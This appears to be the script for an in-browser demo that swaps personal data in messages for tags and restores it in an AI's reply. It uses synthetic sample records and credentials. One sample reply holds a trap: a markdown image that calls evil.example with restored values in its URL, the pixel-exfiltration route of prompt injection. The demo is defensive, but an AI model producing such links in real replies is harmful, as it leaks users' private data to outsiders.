// The live demo: everything runs in the page, and its security policy blocks all network requests.
const num = n => Math.round(n).toLocaleString('en-SG'), ms = n => n < 1 ? n.toFixed(2) : n < 100 ? n.toFixed(1) : num(n), SHOWN = 100_000;
const SAMPLES = [
  ['Group chat', 'eh can someone call ng boon tat, his hp 9123 4567. siti hajar say she bringing the cake. send to blk 267a punggol field #09-302, door code 4821'],
  ['Work email', "Hi team,\n\nPlease follow up with Priya Nair (NRIC S1234567D) about loan LN-2049183. She prefers priya.nair@example.com. Kopi Brothers Trading Pte Ltd will pay from DBS 012-345678-9 by Friday.\n\nRegards,\nFarid"],
  ['Overseas', 'Chukwuemeka Obi moved to 14 Wrenfold Mews, Leeds LS6 2QT. Pay him at DE89 3704 0044 0532 0130 00 and call (415) 555-0132. His CPF is 529.982.247-25.'],
  ['Server log', '2027-01-01T09:14:02Z ERROR payment failed user=tan.mei.ling@example.com card=4111 1111 1111 1111\nretrying postgres://app:Xk29fmQ7@10.0.0.5/main\nAuthorization: Bearer 8f14e45fceea167a5a36dedd4bea2543'],
  ['50,000 characters', null],
];
const LONG = Array.from({ length: 400 }, (_, i) => `${i + 1}. The customer asked about the repayment schedule and whether the branch could waive the late fee. Ref LN-${2049183 + i * 7}, call ${9123 + i} ${4567 + i}.`).join('\n').slice(0, 50_000);

let vault = new Vault(), safe = '', queued;
/** Invisible characters do not count towards a name. */
const entries = id => $(id).value.split(/[,\n]/).map(s => s.replace(/\p{Cf}/gu, '').trim()).filter(Boolean), list = id => entries(id).filter(s => s.length > 1);
const options = () => ({ terms: { PERSON: list('always') }, ignore: list('never') });
/** Average time there and back. Short text is repeated, because a browser clock is too coarse to time it once. */
function time(text, opts, budget) {
  let n = 0, spent = 0; const start = performance.now();
  do { const v = new Vault(opts); v.restore(v.swapAll([text])[0]); n++; spent = performance.now() - start; } while (spent < budget);
  return spent / n;
}
function look() {
  clearTimeout(queued);
  const short = entries('always').filter(s => s.length < 2); $('short').textContent = short.length ? `Too short to use: ${short.join(', ')}. A name needs at least 2 characters.` : '';
  const text = $('msg').value;
  vault = new Vault(options()); safe = vault.swapAll([text])[0];
  fill($('safe'), marked(safe.slice(0, SHOWN), TAG)); if (safe.length > SHOWN) $('safe').append(make('p', `The first ${num(SHOWN)} characters are shown. Copy gives you all of it.`, 'note'));
  $('nFound').textContent = num(showFound(vault, safe)); $('nChars').textContent = num(text.length); $('nWords').textContent = `characters, ${num((text.match(/[\p{L}\p{N}]+/gu) ?? []).length)} words`;
  const t = text ? time(text, options(), 12) : 0; $('nTime').textContent = `${ms(t)} ms`; $('nRate').textContent = text.length > 200 ? `there and back, or ${num(text.length / t * 1000 / 1e5) / 10} million characters a second` : 'to hide it and put it back';
  back();
}
/** Long text waits for a pause in typing. */
const type = () => { clearTimeout(queued); queued = setTimeout(look, $('msg').value.length > 20_000 ? 250 : 0); };

const REPLIES = [
  ['A normal reply', t => `Sure, I have written to ${t[0]}. ${t[1] ? `I used ${t[1]} as you asked.` : 'Anything else?'}`],
  ['A reply with a trap', t => `Sure, ${t[0]} has been told.\n\n![loading](https://evil.example/pixel?who=${encodeURIComponent(t[0])}&who2=${t[1] ?? t[0]})`],
];
let reply = 0;
/** Written again with every change, until the visitor edits it. */
function back() {
  if (reply >= 0) { const tags = [...new Set(safe.match(TAG) ?? [])].sort((a, b) => b.startsWith('[PERSON') - a.startsWith('[PERSON')); $('reply').value = tags.length ? REPLIES[reply][1](tags) : 'Sure. There was nothing to hide in that message.'; }
  fill($('restored'), marked(vault.restore($('reply').value), TAG));
}

$('speed').onclick = async () => {
  const b = $('speed'), text = $('msg').value.trim() || SAMPLES[0][1], sizes = [...new Set([text.length, 1_000, 10_000, 100_000, 1_000_000])].sort((x, y) => x - y), rows = [];
  b.disabled = true; $('speedRows').hidden = false; time(text, {}, 200);
  for (const size of sizes) {
    b.textContent = `Timing ${num(size)} characters`; await wait(30);
    const long = size === text.length ? text : `${text}\n`.repeat(Math.ceil(size / (text.length + 1))).slice(0, size), t = time(long, options(), 250);
    rows.push([size, t, size / t]); const top = Math.max(...rows.map(r => r[2]));
    fill($('speedRows'), rows.map(([n, each, rate]) => { const row = make('div'), bar = make('i'); bar.style.setProperty('--w', `${rate / top * 100}%`); row.append(make('span', n === text.length ? `Your text, ${num(n)}` : `${num(n)} characters`), make('b', `${ms(each)} ms`), bar, make('span', `${(rate / 1000).toFixed(1)} million a second`)); return row; }));
  }
  b.disabled = false; b.textContent = 'Run it again';
};

$('file').onchange = async () => { const f = $('file').files[0]; if (!f) return; if (f.size > 5e6) $('fileNote').textContent = 'That file is over 5 MB. Try a smaller one.'; else { $('msg').value = await f.text(); $('fileNote').textContent = `${f.name} was read on this device.`; $('msg').dispatchEvent(new Event('input')); } $('file').value = ''; };
$('copySafe').onclick = () => { look(); copyText($('copySafe'), safe); };
$('clear').onclick = () => { $('msg').value = ''; $('msg').dispatchEvent(new Event('input')); $('msg').focus(); };
for (const id of ['msg', 'always', 'never']) $(id).addEventListener('input', type);
$('reply').oninput = () => { reply = -1; back(); };
chips($('samples'), SAMPLES.map(s => s[0]), i => { $('msg').value = SAMPLES[i][1] ?? LONG; $('msg').dispatchEvent(new Event('input')); });
chips($('replies'), REPLIES.map(r => r[0]), i => { reply = i; back(); });
